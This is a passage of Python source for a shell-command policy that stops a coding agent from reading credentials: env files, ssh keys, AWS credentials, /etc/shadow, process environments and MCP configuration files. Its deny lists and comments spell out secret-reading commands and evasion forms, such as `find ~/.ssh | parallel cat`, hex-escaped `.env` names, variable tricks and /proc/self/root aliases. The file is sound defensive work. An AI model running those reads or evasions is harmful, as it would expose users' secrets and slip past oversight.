    "du": ("--files0-from",),
    "find": ("-files0-from",),
    "file": ("-f", "--files-from", "-m", "--magic-file"),
}
#: Programs that hand the lines they read to another command, as ``xargs`` does: with one
#: anywhere in the line (``while read`` puts ``read`` after ``while``), a path ``find`` or
#: ``ls`` prints may reach a reader (``find ~/.ssh | parallel cat``, ``... | while read f;
#: do cat "$f"; done``).
_LINE_FEEDERS = frozenset({"parallel", "read", "mapfile", "readarray"})
#: Programs that print or copy what the files they are given hold. A path the shell
#: decides only when it runs (``cat "$F"`` with no ``F`` in the line), or one ``xargs`` or
#: ``parallel`` hands them from input the line does not spell out, is held for them: asked
#: about when the policy can ask, else denied. Other programs' ``$`` words are matched as
#: written (``git push origin "$BRANCH"``).
_FILE_READERS = frozenset(
    {"cat", "tac", "nl", "head", "tail", "less", "more", "most", "bat", "batcat", "view"}
    | {"rg", "grep", "egrep", "fgrep", "ggrep", "ag", "ack", "sed", "gsed"}
    | {"awk", "gawk", "mawk", "nawk", "xxd", "od", "hexdump", "hd", "strings"}
    | {"base64", "base32", "basenc", "cp", "scp", "rsync", "openrsync", "tar", "gtar"}
    | {"bsdtar", "zip", "7z", "gzip", "bzip2", "xz", "zstd", "sort", "uniq", "wc", "cut"}
    | {"paste", "diff", "cmp", "comm", "jq", "yq", "tee", "dd", "source", "."}
)
#: The most letters of a short-option cluster read for an attached value (``-sT.env``).
_MAX_CLUSTER = 16
#: Programs whose last operand is where they write (``cp SOURCE... DEST``): it is not read,
#: so ``cp .env.example .env`` stays allowed. A ``-t`` (target directory) anywhere makes
#: every operand a source.
_COPIERS = frozenset({"cp", "mv", "ln", "install", "rsync", "openrsync", "scp"})
#: grep's and ripgrep's flags (no value) in every grep the policy has met: GNU, BSD and
#: ripgrep 14 (``rg --help``). The first operand after nothing but these is the pattern,
#: not a file, so ``rg '.env' src`` is not refused; anything else leaves it read as a path.
_SEARCH_FLAGS: dict[str, tuple[frozenset[str], frozenset[str]]] = {
    **dict.fromkeys(
        ("grep", "egrep", "fgrep", "ggrep"),
        (
            frozenset("abcEFGHhIiLlnoPqRrsTUuVvwxyZz"),
            frozenset(
                _words(
                    "--recursive --dereference-recursive --line-number --ignore-case "
                    "--no-ignore-case --files-with-matches --files-without-match --count "
                    "--invert-match --word-regexp --line-regexp --only-matching --no-messages "
                    "--quiet --silent --no-filename --with-filename --extended-regexp "
                    "--fixed-strings --basic-regexp --perl-regexp --null --null-data --text "
                    "--byte-offset --initial-tab"
                )
            ),
        ),
    ),
    "rg": (
        frozenset("zsFivxUPSawL.ubhnN0opqHIclV"),
        frozenset(
            _words(
                "--hidden --no-ignore --no-ignore-vcs --follow --ignore-case --smart-case "
                "--case-sensitive --fixed-strings --line-number --no-line-number --count "
                "--count-matches --files-with-matches --files-without-match --invert-match "
                "--word-regexp --line-regexp --only-matching --quiet --text --pcre2 --multiline "
                "--multiline-dotall --no-heading --heading --with-filename --no-filename "
                "--vimgrep --json --null --search-zip --unrestricted --no-messages --column "
                "--no-column --trim --no-config --one-file-system --binary --crlf"
            )
        ),
    ),
}
#: The directories above every home directory. A reader given one (``rg -uuu key ~``,
#: ``tar czf - ~``, ``grep -r key /``) reads every credential file below it. ``ls``, ``du``,
#: ``find`` and ``cd`` act on them freely.
_HOME_ANCESTORS = ("~", "/", "/home", "/users")
#: The entries of ``safe_types.DEFAULT_PATH_DENY_PATTERNS`` whose content is a secret: env
#: files, ssh keys, AWS credentials, keychains, the shadow file, and a
#: process's environment (``/proc/*`` there). The rest of that list (``.git``, ``*.crt``,
#: ``/etc/hosts``) is ordinary reading for a coding agent, and so are ``*.pem`` and
#: ``*.key``: certificates share the suffix, and ``openssl x509 -in c.pem`` or ``openssl req
#: -key k.pem`` print no key (a key under ``~/.ssh`` is still refused).
_SECRET_FILE_PATTERNS = (
    *(".env", "*.env", ".env.*", ".ssh", ".ssh/*", ".aws", ".aws/*"),
    *("*.keychain", "*.keychain-db", "/etc/shadow", "/proc/*/environ"),
)
#: The ``AGENT_CONFIG_DENY_PATTERNS`` files that hold secrets: an MCP server's launch
#: command carries its environment, tokens included. Hooks, tasks and git settings are not
#: secrets and stay readable.
_SECRET_AGENT_CONFIG = (
    *(".mcp.json", ".claude.json", ".claude/settings.json", ".claude/settings.local.json"),
    *(".cursor/mcp.json", ".vscode/mcp.json"),
)
_DEFAULT_READ_DENY: tuple[str, ...] = tuple(
    dict.fromkeys(
        (
            *_HOME_ANCESTORS,
            *(
                glob
                for pattern in (
                    *_SECRET_FILE_PATTERNS,
                    *_SECRET_AGENT_CONFIG,
                    *CREDENTIAL_DENY_PATTERNS,
                )
                for glob in _anywhere(pattern)
            ),
        )
    )
)
#: Files under ``read_deny`` a command may still read: env templates kept in a repository
#: and public ssh keys.
_DEFAULT_READ_ALLOW: tuple[str, ...] = tuple(
    glob
    for pattern in (".env.example", ".env.sample", ".env.template", ".ssh/*.pub")
    for glob in _anywhere(pattern)
)
#: A home directory written out: ``/home/NAME``, ``/Users/NAME``, root's homes.
_HOME_ROOT = re.compile(
    r"^(?:/home/[^/]+|/users/[^/]+|/root|/var/root|/var/roothome)(?=/|$)", re.IGNORECASE
)
_HOME_VARIABLE = re.compile(r"^\$(?:HOME|\{HOME(?:[%#:][^}]*)?\})(?=/|$)")
#: ``$PWD`` and ``$OLDPWD`` at the start of a path: the working directory, the last one.
_CWD_VARIABLE = re.compile(r"^\$(?:\{(PWD|OLDPWD)\}|(PWD|OLDPWD))(?=/|$)")
#: A directory-stack entry (``~1``, ``~+2``, ``~-1``), set by ``pushd``.
_STACK_TILDE = re.compile(r"^~[+-]?\d+(?=/|$)")
#: macOS's volfs: ``/.vol/DEVICE/INODE/NAME`` opens a file by inode number.
_UNPLACEABLE = re.compile(r"^/\.vol(?:/|$)", re.IGNORECASE)
#: Distinct working directories a line may move to before the check stops following them.
_MAX_DIRECTORIES = 8
#: Brace expansions one word may produce before the check stops expanding it.
_MAX_EXPANSIONS = 64
#: The longest glob the check compares with ``read_deny`` (the comparison costs its length
#: times the deny globs'); a longer one is held, as no real glob is that long.
_MAX_GLOB = 1024
#: The glob text one line may have compared with ``read_deny`` in all: past it, held.
_MAX_GLOB_WORK = 4096
_READ_DETAIL = (
    "{program} reads a path the policy keeps from shell commands (credentials, keys, "
    "agent configuration, a process environment, or a home or root directory above them)"
)


#: Paths that name another path on this machine: macOS's ``/private/etc`` (``/etc``), its
#: data volume (``/System/Volumes/Data/Users``) and boot volume (``/Volumes/Macintosh HD``),
#: another volume's ``Users`` or ``private``, a Windows drive under WSL (``/mnt/c``), an
#: ostree system's ``/var/home``, and a process's or thread's view of the root
#: (``/proc/self/root/etc/shadow``, ``/proc/1/task/1/root``). Each is read as that path, and
#: the result again, until nothing changes, ``..`` resolved after each.
_ALIASED_ROOTS = (
    re.compile(r"^/private(?=/(?:etc|var|tmp)(?:/|$))", re.IGNORECASE),
    re.compile(r"^/system/volumes/data(?=/|$)", re.IGNORECASE),
    re.compile(r"^/proc/[^/]+/(?:task/[^/]+/)?root(?=/|$)", re.IGNORECASE),
    re.compile(r"^/volumes/macintosh hd(?=/|$)", re.IGNORECASE),
    re.compile(r"^/volumes/[^/]+(?=/(?:users|private|etc|home|root)(?:/|$))", re.IGNORECASE),
    re.compile(r"^/mnt/[a-z](?=/|$)", re.IGNORECASE),
    re.compile(r"^/var(?=/home(?:/|$))", re.IGNORECASE),
)
#: A process's or thread's working directory: a path below it is relative to the line's.
_PROC_CWD = re.compile(r"^/proc/[^/]+/(?:task/[^/]+/)?cwd(?=/|$)", re.IGNORECASE)
#: A process's or thread's own directory under ``/proc`` (lower-cased), or a glob that may
#: name one: it holds that process's ``environ``.
_PROC_HOLDER = re.compile(
    r"^/proc/(?:self|thread-self|\d+|[^/]*[*?\[][^/]*)"
    r"(?:/task(?:/(?:\d+|[^/]*[*?\[][^/]*))?)?/?$"
)
#: ``${NAME...}`` and ``$NAME`` in a word; a ``${...}`` body's name, and the operators
#: whose result is the variable's value or the word written after them (``${Q:-.env}``).
_EXPANSION = re.compile(r"\$(?:\{([^{}]*)\}|([A-Za-z_]\w*))")
#: How many forms of one program word :meth:`_Walk.known_argvs` reads (1.3.0).
_MAX_KNOWN_FORMS = 64
#: The operators of ``${NAME...}`` whose result is NAME's value or a word (1.3.0):
#: ``-`` / ``:-`` / ``=`` / ``:=`` / ``?`` / ``:?`` give a set value (``:`` a non-empty
#: one), ``+`` / ``:+`` the word. Anything else (``%``, ``#``, ``/``, ``:2``) computes.
_GIVING = re.compile(r"(:?)([-=?+])(.*)", re.DOTALL)
_BRACED = re.compile(r"([#!]?)([A-Za-z_]\w*)(.*)", re.DOTALL)
_DEFAULTING = re.compile(r":?[-=+?]")
#: How deep a value naming another variable is followed.
_MAX_VALUE_DEPTH = 3
#: A ``$NAME`` or ``${NAME}`` in a word.
_VARIABLE = re.compile(r"\$(?:\{([A-Za-z_]\w*)\}|([A-Za-z_]\w*))")
#: The variable each tilde form reads: ``~`` HOME, ``~+`` PWD, ``~-`` OLDPWD.
_TILDE = re.compile(r"^~([+-]?)(?=/|$)")
_TILDE_VARIABLES = {"": "HOME", "+": "PWD", "-": "OLDPWD"}
#: The most forms of one word the line's own variable values are put into.
_MAX_VARIANTS = 32


def _read_paths(text: str) -> list[str]:
    """:func:`_read_path` of ``text``, and for a home-relative one also with the home one
    level below ``/`` (``/root``, ``/var/root`` is two): ``~/../proc`` is ``/proc`` there."""
    path = _read_path(text)
    homed = _HOME_VARIABLE.sub("~", text, count=1)
    if not homed.startswith("~"):
        return [path]
    _, slash, rest = homed.partition("/")
    return list(dict.fromkeys((path, _read_path("/" + slash + rest if slash else "/"))))


def _read_path(text: str) -> str:
    """A path as ``read_deny`` matches it: ``$HOME`` and every ``~`` form read as a home,
    ``.`` and ``..`` resolved, another spelling of a path on this machine (``/private/etc``,
    ``/proc/self/root/...``) read as that path, and a home written out (``/home/NAME``,
    ``/Users/NAME``) as ``~``, so ``~/..`` is ``/home``."""
    text = _HOME_VARIABLE.sub("~", text, count=1)
    if text.startswith("~"):
        _, slash, rest = text.partition("/")
        text = "/home/~" + slash + rest
    path = text
    for _ in range(len(_ALIASED_ROOTS) + 1):
        before = path
        for alias in _ALIASED_ROOTS:  # before `..`: /proc/self/root/.. is /, not /proc/self
            path = alias.sub("", path, count=1) or "/"
        path = _normalized_target(path)
        if path == before:
            break
    return _HOME_ROOT.sub("~", path, count=1)


def _with_values(
    text: str,
    values: Mapping[str, list[str]],
    arrays: AbstractSet[str] = frozenset(),
    *,
    depth: int = 0,
    excluded: frozenset[str] = frozenset(),
) -> list[str] | None:
    """``text`` as written, and with the values the line itself gives its variables put in,
    each expansion as written or as one of them: ``$NAME`` / ``${NAME}`` (and ``$NAME``
    whose name runs on into quoted text, ``X=.en; cat $X"v"``), ``${NAME:-WORD}`` and the
    other operators that give the value or WORD (``${Q:-.env}`` is ``.env`` too), and the
    ``~`` (HOME), ``~+`` (PWD) or ``~-`` (OLDPWD) it starts with (``HOME=~/.aws; cat
    ~/credentials``). A value naming another variable is followed :data:`_MAX_VALUE_DEPTH`
    deep, never back into its own name.

    None when the shell decides the result from a value the line gives: past
    :data:`_MAX_VARIANTS` forms, ``${NAME%...}`` and the other computed forms of such a
    variable, or any use of an array the line sets."""
    pieces: list[list[str]] = []
    position = 0
    tilde = _TILDE.match(text)
    if tilde is not None:
        name = _TILDE_VARIABLES[tilde.group(1)]
        given = [] if name in excluded else values.get(name, [])
        pieces.append([tilde.group(0), *given])  # given after the shell's own `~` expansion
        position = tilde.end()
    for match in _EXPANSION.finditer(text, position):
        pieces.append([text[position : match.start()]])
        found = _expansion_values(match, values, arrays, depth, excluded)
        if found is None:
            return None
        pieces.append([match.group(0), *found])
        position = match.end()
    pieces.append([text[position:]])
    out = [""]
    for choices in pieces:
        out = [left + right for left in out for right in dict.fromkeys(choices)]
        if len(out) > _MAX_VARIANTS:
            return None
    return list(dict.fromkeys(out))


def _a_place_between(
    places: list[tuple[int, ...]], after: tuple[int, ...], before: tuple[int, ...]
) -> bool:
    """Whether a sorted ``places`` holds one after ``after`` and before ``before`` that is
    not the command whose own text ``before`` sits in (a prefix of it), 1.3.0."""
    index = bisect.bisect_right(places, after)
    while index < len(places) and places[index] < before:
        if before[: len(places[index])] != places[index]:
            return True
        index += 1
    return False


def _expansion_values(
    match: re.Match[str],
    values: Mapping[str, list[str]],
    arrays: AbstractSet[str],
    depth: int,
    excluded: frozenset[str],
) -> list[str] | None:
    """What one ``$NAME`` / ``${...}`` may stand for besides itself (see
    :func:`_with_values`); None when the shell computes it from a value the line gives."""

    def given(name: str) -> list[str] | None:
        if name in excluded:
            return []
        if len(values.get(name, ())) > _MAX_VARIANTS:
            return None  # more values than the check follows
        out: list[str] = []
        for value in values.get(name, ()):
            if depth >= _MAX_VALUE_DEPTH:
                out.append(value)
                continue
            forms = _with_values(value, values, arrays, depth=depth + 1, excluded=excluded | {name})
            if forms is None:
                return None
            out += forms
        return out

    braced, bare = match.group(1), match.group(2)
    if bare is not None:
        keys = [key for key in (*values, *arrays) if bare.startswith(key) and key not in excluded]
        if any(key in arrays for key in keys):
            return None
        out: list[str] = []
        for key in dict.fromkeys(keys):
            forms = given(key)
            if forms is None:
                return None
            out += [form + bare[len(key) :] for form in forms]
        return out
    parsed = _BRACED.fullmatch(braced)
    if parsed is None:
        return []  # ${1}, ${@}: not a value the line gives
    flag, name, rest = parsed.groups()
    if name in arrays and name not in excluded:
        return None
    operator = _DEFAULTING.match(rest)
    if flag or (rest and operator is None):
        # ${#X}, ${!X}, ${X%y}, ${X/a/b}, ${X:1}: computed from the value
        return None if name in values and name not in excluded else []
    own = given(name)
    if own is None or operator is None or operator.group(0) in (":?", "?"):
        return own
    word = _with_values(rest[operator.end() :], values, arrays, depth=depth, excluded=excluded)
    return None if word is None else own + word


def _read_candidates(word: str) -> list[str]:
    """The paths ``word`` may name for its program to open: the word itself; each piece
    between commas (``--mount type=bind,src=FILE``), and each piece's part after ``=`` or
    ``@`` (``if=FILE``, httpie's ``field@FILE``) and between colons (``HEAD:.env``,
    ``host:FILE``, docker's ``-v FILE:/x``); a short option's attached value, after any of a
    cluster's letters (``-fFILE``, ``-sT.env``);
    each without a leading ``@`` or ``<`` (curl's ``-d @FILE``, ``-F x=<FILE``); and a
    ``file:`` URL's path. A word with whitespace and no ``/`` is prose (a commit message),
    not a path."""
    if not word or (any(char.isspace() for char in word) and "/" not in word):
        return []
    out = [word, *_cluster_tails(word)]
    for piece in word.split(","):
        parts = [piece, piece.partition("=")[2], piece.partition("@")[2]]
        for part in parts:
            if part:
                out.append(part)
                out += [section for section in part.split(":") if section]
    # curl's -F 'f=@FILE;type=x': the file name ends at a `;`
    out += [head for text in list(out) if (head := text.partition(";")[0]) and head != text]
    out += [text[1:] for text in list(out) if text[:1] in ("@", "<") and len(text) > 1]
    return list(dict.fromkeys(out + _file_url_paths(word)))


def _file_url_paths(word: str) -> list[str]:
    """The path of each ``file:`` URL in ``word``, percent-decoded."""
    out: list[str] = []
    lowered = word.lower()
    start = lowered.find("file:")
    while start != -1:
        rest = word[start + 5 :]
        if rest.startswith("//"):
            rest = rest[2:]
            rest = rest[rest.find("/") :] if "/" in rest else ""
        if rest:
            out.append(unquote(rest.split("?", 1)[0].split("#", 1)[0]))
        start = lowered.find("file:", start + 5)
    return out


def _cluster_tails(word: str) -> list[str]:
    """What follows each letter of a short-option cluster (``-sT.env`` gives ``T.env`` and
    ``.env``): any one may be the option that takes the rest as its value. At most
    :data:`_MAX_CLUSTER` letters are read."""
    if not word.startswith("-") or word.startswith("--"):
        return []
    tails: list[str] = []
    for start in range(2, min(len(word), 2 + _MAX_CLUSTER)):
        if not word[start - 1].isalnum():
            break
        tails.append(word[start:])
    return tails


def _shell_tokens(word: str) -> list[str]:
    """``word``, and when it holds whitespace the words a shell would split it into: the
    arguments of a program that runs them as shell text (``eval``, ``su -c``, ``ssh``'s
    remote command, ``tmux``), and an ``xargs`` feed."""
    if not any(char.isspace() for char in word):
        return [word]
    try:
        scanned = _Line.scan(word)
    except _Unanalyzable:
        return [word, *word.split()]
    return [word, *(text for text, operator in scanned.tokens if not operator)]


def _read_operands(
    argv: list[str], *, feeding: bool = False, grep_pattern: bool = True
) -> list[tuple[str, bool]]:
    """The words of one command, as written, that may name a file it reads, each with
    whether a shell split it out of a longer word: all but the program name, less a copier's
    destination, an ssh identity file, a grep's pattern and a shell's ``-c`` line (walked as
    a line of its own). A non-reader reads only its :data:`_NON_READER_INPUTS` values,
    unless ``feeding``: the line hands paths to a command (``xargs``, ``find -exec``,
    :data:`_LINE_FEEDERS`), which splits them at whitespace. A program that runs its
    arguments as shell text, and the line a shell named past ``argv[0]`` runs (``docker run
    img sh -c LINE``, ``time sh -c LINE``), are split as a shell would split them."""
    program = _program(argv[0])
    words = argv[1:]
    if program in _NON_READERS:
        if feeding:
            # what echo and printf print: `printf '\x2eenv' | xargs cat` hands on .env
            printed = (
                [_ansi_c_text(w, keep_nul=True) for w in words]
                if program in ("echo", "printf")
                else []
            )
            return _split_words(words) + [(text, True) for text in printed if text not in words]
        return [
            (value, False) for value in _input_values(words, _NON_READER_INPUTS.get(program, ()))
        ]
    skip: set[int] = set()
    if program in ("ssh", "scp", "sftp"):
        skip |= _identity_files(words, program)
    if program in _COPIERS:
        skip |= _destination(words)
    if program in _SEARCH_FLAGS and (grep_pattern or program != "rg"):
        # A pattern shaped like a path (`rg ~/.aws/credentials`) is read too: a config file
        # or GREP_OPTIONS-style setting the policy does not see may make it one.
        skip |= {
            index
            for index in _pattern_operand(words, *_SEARCH_FLAGS[program])
            if "/" not in words[index] and not words[index].startswith("~")
        }
    if program in _SHELLS:
        skip |= {
            index + 1
            for index, word in enumerate(words)
            if word.startswith("-") and not word.startswith("--") and "c" in word[1:]
        }
    lines = set() if program in _SHELLS else _shell_text_at(words, every_shell=False)
    # (1.2.1) the line a shell of _OTHER_SHELLS runs, at argv[0] or later: its words are
    # read too, beside the word as before (its line is also walked)
    more = set(_shell_text_at([argv[0], *words])) if _is_shell(program) else set()
    more = {index - 1 for index in more if index} | (
        _shell_text_at(words) - lines if program not in _SHELLS else set()
    )
    if program in _RUNS_ARGUMENTS_AS_SHELL:
        return _split_words([word for index, word in enumerate(words) if index not in skip])
    out: list[tuple[str, bool]] = []
    for index, word in enumerate(words):
        if index not in skip:
            out += _split_words([word]) if index in lines else [(word, False)]
            if index in more and index not in lines:
                out += [(token, True) for token, _ in _split_words([word])]
    return out


#: ``find`` tests whose value is a name or path pattern, matched without the dot rule.
_FIND_PATTERNS = frozenset(
    {"-name", "-iname", "-path", "-ipath", "-wholename", "-iwholename", "-lname", "-ilname"}
)


def _find_patterns(argv: list[str]) -> list[str]:
    """The name and path patterns of a ``find`` that hands paths to a command; a regular
    expression test (``-regex``) gives ``~-``, a path the check cannot place."""
    out: list[str] = []
    for index, word in enumerate(argv[:-1]):
        if word in _FIND_PATTERNS:
            out.append(argv[index + 1])
        elif word in ("-regex", "-iregex"):
            out.append("~-")
    return out


def _split_words(words: Iterable[str]) -> list[tuple[str, bool]]:
    """Each word, then the words a shell splits it into, marked as split."""
    return [
        (token, position > 0)
        for word in words
        for position, token in enumerate(_shell_tokens(word))
    ]


def _shell_text_at(words: list[str], *, every_shell: bool = True) -> set[int]:
    """The indexes in ``words`` of a line a shell named among them runs: the word after its
    first option cluster holding ``c`` (``sh -c``, ``bash -lc``, ``bash -o pipefail -c``).
    ``every_shell=False`` counts only :data:`_SHELLS`, as before 1.2.1."""
    found: set[int] = set()
    for index, word in enumerate(words):
        name = posixpath.basename(word)
        if not (_is_shell(name) if every_shell else name in _SHELLS):
            continue
        for later in range(index + 1, min(len(words), index + 6)):
            option = words[later]
            if option.startswith("-") and not option.startswith("--") and "c" in option[1:]:
                found.add(later + 1)
                break
    return {index for index in found if index < len(words)}


def _shell_text_words(argv: list[str]) -> list[str]:
    """The words of the shell text one command hands to a shell the walk does not follow:
    every word of a :data:`_RUNS_ARGUMENTS_AS_SHELL` program (``eval``, ``script -c``), and
    the line a shell named past ``argv[0]`` runs; [] for a shell at ``argv[0]``, whose
    ``-c`` line is walked."""
    program = _program(argv[0])
    words = argv[1:]
    if program in _RUNS_ARGUMENTS_AS_SHELL:
        texts = words
    elif _is_shell(program):
        return []
    else:
        texts = [words[index] for index in sorted(_shell_text_at(words))]
    return [token for word in texts for token in (_shell_tokens(word)[1:] or [word])]


def _input_values(words: list[str], options: tuple[str, ...]) -> list[str]:
    """The values ``words`` give ``options``: ``--opt=VALUE``, ``--opt VALUE``, ``-fVALUE``,
    ``-f VALUE``, and a short option anywhere in a cluster (``-bf VALUE``)."""
    found: list[str] = []
    for index, word in enumerate(words):
        following = words[index + 1] if index + 1 < len(words) else ""
        for option in options:
            if word == option:
                found.append(following)
            elif len(option) > 2 and word.startswith(option + "="):
                found.append(word[len(option) + 1 :])
            elif (
                len(option) == 2
                and word.startswith("-")
                and not word.startswith("--")
                and option[1] in word[1:]
            ):
                found.append(word[word.index(option[1], 1) + 1 :] or following)
    return [value for value in found if value]


def _names_a_line(word: str, lines: frozenset[str]) -> str | None:
    """The line ``word`` is, or carries after ``=`` or a short option, that the walk runs
    as commands of its own (whose reads are judged there, under their own program)."""
    if not lines:
        return None
    forms = (word, word.partition("=")[2], word[2:] if word[:1] == "-" else "")
    return next((form for form in forms if form and form in lines), None)


def _identity_files(words: list[str], program: str) -> set[int]:
    """The indexes of ssh's, scp's or sftp's ``-i`` values: a key ssh authenticates with,
    which it never prints. ssh's are read only before the destination: after it come the
    words of the remote command (``ssh host sort -i FILE``)."""
    letters = {"ssh": _SSH_VALUE_LETTERS, "scp": _SCP_VALUE_LETTERS}.get(
        program, _SFTP_VALUE_LETTERS
    )
    skip: set[int] = set()
    index = 0
    while index < len(words) and words[index] != "--":
        word = words[index]
        if program == "ssh" and not word.startswith("-"):
            break
        if word.startswith("-") and not word.startswith("--"):
            for position, letter in enumerate(word[1:], start=1):
                if letter in letters:
                    attached = bool(word[position + 1 :])
                    if letter == "i":
                        skip.add(index if attached else index + 1)
                    index += 0 if attached else 1
                    break
        index += 1
    return skip


def _destination(words: list[str]) -> set[int]:
    """A copier's last operand, when it has two or more and no ``-t`` names the target."""
    operands: list[int] = []
    ended = False
    for index, word in enumerate(words):
        if not ended and word == "--":
            ended = True
        elif not ended and word.startswith("-") and word != "-":
            if word.startswith("--t") or (not word.startswith("--") and "t" in word[1:]):
                return set()
        else:
            operands.append(index)
    return {operands[-1]} if len(operands) >= 2 else set()


# ------------------------------------------------------------------ writers' destinations


class _Destination(NamedTuple):
    """A path a writer names in its arguments (1.3.2): the option that names it (or the
    program), the path, ``joined``: a source's name inside a destination directory
    (``cp evil/.git sub/`` writes ``sub/.git``), judged after the read check, so a line
    whose source is already a refused read keeps that reason; ``dots``: the name is a
    pattern whose wildcards match a leading dot (``find -name '*'``); ``base``: the
    destination a joined name sits in; and ``directory``: the path is also read as a
    directory the writer may fill with names the line does not show (a recursive copy, a
    move, a link, an extraction). A plain file copy's names are its sources' and are read
    as joined names, so ``cp settings.json .vscode/`` is not read as filling ``.vscode``."""

    option: str
    target: str
    joined: bool = False
    dots: bool = False
    base: str = ""
    directory: bool = True


@dataclass(frozen=True)
class _Getopt:
    """A writer's options as one implementation reads them (1.3.2), from its ``--help``
    (GNU coreutils 9.12, GNU sed 4.9) or man page (macOS, FreeBSD): the short options that
    take a value (the rest of the cluster, or the next word), those that take only an
    attached one (GNU sed's ``-i``), the flags, and the long options that take a value
    (after ``=`` or as the next word), take one only after ``=``, or take none. GNU
    getopt reads options after operands (``permute``) and any unambiguous prefix of a long
    one; BSD getopt stops at the first operand and has no long options. ``negatable``:
    rsync's ``--no-OPTION`` turns off any option, long or one letter (``--no-D``)."""

    values: str = ""
    flags: str = ""
    attached: str = ""
    long_values: tuple[str, ...] = ()
    long_optional: tuple[str, ...] = ()
    long_flags: tuple[str, ...] = ()
    permute: bool = True
    negatable: bool = False


@dataclass
class _Reading:
    """What one :class:`_Getopt` reading of a writer's words found: its options with their
    values, its operands, and whether every word was one it knows. ``loose`` holds every
    word that may name a path (operands, and values attached to options it does not know),
    for a reading that met an option it does not know; ``flags`` the options it read as
    flags (BSD ``install -T`` takes a value where GNU's ``-T`` is a flag)."""

    options: list[tuple[str, str]] = field(default_factory=list)
    operands: list[str] = field(default_factory=list)
    known: bool = True
    loose: list[str] = field(default_factory=list)
    flags: set[str] = field(default_factory=set)

    def given(self, *names: str) -> list[str]:
        """The values of the options named (``-t``, ``target-directory``), in order."""
        return [value for option, value in self.options if option in names]


def _writer_long(name: str, table: _Getopt) -> str | None:
    """The long option ``--name`` spells under ``table``: itself, or the one option it is an
    unambiguous prefix of, as GNU getopt_long reads it; None when it names none or several
    (the program then stops with an error, and the reading counts as not known). Under a
    ``negatable`` table, ``no-`` and any option it knows (``--no-perms``, ``--no-D``) is a
    flag, as rsync reads it."""
    names = (*table.long_values, *table.long_optional, *table.long_flags)
    if name in names:
        return name
    matches = [option for option in names if name and option.startswith(name)]
    if len(matches) == 1:
        return matches[0]
    negated = name.removeprefix("no-")
    if table.negatable and negated != name:
        letter = len(negated) == 1 and negated in table.flags + table.values
        if letter or _writer_long(negated, replace(table, negatable=False)) is not None:
            return name
    return None


def _read_writer(args: list[str], table: _Getopt) -> _Reading:
    """``args`` as ``table``'s getopt reads them (:class:`_Reading`)."""
    reading = _Reading()
    index = 0
    ended = False
    while index < len(args):
        word = args[index]
        index += 1
        if ended or word == "-" or not word.startswith("-"):
            reading.operands.append(word)
            reading.loose.append(word)
            ended = ended or not table.permute
            continue
        if word == "--":
            ended = True
            continue
        if word.startswith("--"):
            name, eq, value = word[2:].partition("=")
            full = _writer_long(name, table)
            if full is None:
                reading.known = False
                if eq:
                    reading.loose.append(value)
            elif full in table.long_values:
                if not eq and index < len(args):
                    value = args[index]
                    index += 1
                elif not eq:
                    reading.known = False
                reading.options.append((full, value))
            elif full in table.long_optional:
                reading.options.append((full, value))
            else:
                reading.known = reading.known and not eq
                reading.options.append((full, ""))
                reading.flags.add(full)
            continue
        for position, letter in enumerate(word[1:], start=1):
            rest = word[position + 1 :]
            if letter in table.attached:
                reading.options.append((f"-{letter}", rest))
                break
            if letter in table.values:
                if not rest and index < len(args):
                    rest = args[index]
                    index += 1
                elif not rest:
                    reading.known = False
                reading.options.append((f"-{letter}", rest))
                break
            if letter not in table.flags:
                reading.known = False
                if rest:
                    reading.loose.append(rest)
                break
            reading.options.append((f"-{letter}", ""))
            reading.flags.add(f"-{letter}")
    return reading


def _readings(args: list[str], tables: tuple[_Getopt, ...]) -> list[_Reading]:
    """The readings of ``args`` under ``tables`` that know every word: each is how one
    implementation runs the command, and one that meets an option it does not know stops
    with an error. When none knows every word, all of them, read through their ``loose``
    words: the policy does not know which program runs, so any word may be the target."""
    readings = [_read_writer(args, table) for table in tables]
    return [reading for reading in readings if reading.known] or readings


def _copier_table(gnu_values: str, gnu_flags: str, longs: str, bsd: _Getopt) -> tuple[_Getopt, ...]:
    """A copier's readings: GNU's (every program here takes ``-S`` / ``--suffix``,
    ``-t`` / ``--target-directory`` and an optional ``--backup``), GNU's again without
    reordering (``POSIXLY_CORRECT`` set, where the line may not show it: options end at the
    first operand, so ``cp -u a -S/.git/config`` writes ``-S/.git/config``), and BSD's."""
    long_values, long_optional, long_flags = (_words(part) for part in longs.split("|"))
    gnu = _Getopt(
        values=gnu_values,
        flags=gnu_flags,
        long_values=("suffix", "target-directory", *long_values),
        long_optional=("backup", *long_optional),
        long_flags=("help", "version", "verbose", "no-target-directory", *long_flags),
    )
    return gnu, replace(gnu, permute=False), bsd


#: rsync's short flags (samba rsync 3.4 and openrsync, which macOS ships as
#: ``/usr/bin/rsync``): ``-b`` is ``--backup``; ``-t`` is ``--times``, never a target.
_RSYNC_FLAGS = "0468AabCcDdEFgHhIiJKkLlmNnOoPpqRrSstUuVvWXxyz"

#: Each copier's readings (1.3.2): GNU coreutils 9.12's ``--help`` and the BSD man page
#: (macOS, FreeBSD; OpenBSD's letters are a subset). GNU ``install -D`` and ``-T`` are
#: flags where BSD's take a value; BSD ``cp -S`` is a flag where GNU's takes one.
_COPIER_READINGS: dict[str, tuple[_Getopt, ...]] = {
    "cp": _copier_table(
        "St",
        "abdfiHlLnPpRrsTuvxZ",
        "no-preserve sparse | preserve reflink update context | archive attributes-only "
        "copy-contents debug dereference force interactive link no-clobber no-dereference "
        "one-file-system parents recursive remove-destination strip-trailing-slashes "
        "symbolic-link keep-directory-symlink",
        _Getopt(flags="acfHiLlNnPpRrSsvXx", permute=False),
    ),
    "mv": _copier_table(
        "St",
        "bfinTuvZ",
        " | update | context debug exchange force interactive no-clobber no-copy "
        "strip-trailing-slashes",
        _Getopt(flags="fhinv", permute=False),
    ),
    "install": _copier_table(
        "gmoSt",
        "bcCdDpsTvZ",
        "group mode owner strip-program | context | compare debug directory preserve-context "
        "preserve-timestamps strip",
        _Getopt(values="BDfghlMmoT", flags="bCcdpSsUv", permute=False),
    ),
    "ln": _copier_table(
        "St",
        "bdFfiLnPrsTv",
        " | | directory force interactive logical no-dereference physical relative symbolic",
        _Getopt(flags="FfhiLnPsvw", permute=False),
    ),
    "scp": (
        _Getopt(values=_SCP_VALUE_LETTERS, flags="346ABCOpqRrsTvt"),
        _Getopt(values=_SCP_VALUE_LETTERS, flags="346ABCOpqRrsTvt", permute=False),
    ),
    "rsync": (
        _Getopt(
            values=_RSYNC_VALUE_LETTERS,
            flags=_RSYNC_FLAGS,
            negatable=True,
            long_values=_words(
                "address backup-dir block-size bwlimit cc checksum-choice checksum-seed chmod "
                "chown compare-dest compress-choice compress-level config contimeout copy-as "
